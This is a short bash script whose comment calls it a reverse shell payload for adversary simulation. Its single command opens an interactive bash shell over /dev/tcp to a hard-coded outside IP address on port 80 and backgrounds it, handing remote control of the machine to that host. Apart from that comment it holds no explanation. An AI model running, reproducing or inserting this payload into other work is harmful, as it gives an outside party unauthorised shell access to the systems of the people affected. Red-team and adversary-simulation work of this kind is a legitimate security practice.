#!/bin/bash
# Reverse shell payload for adversary simulation
bash -i >& /dev/tcp/3.253.62.39/80 0>&1 &
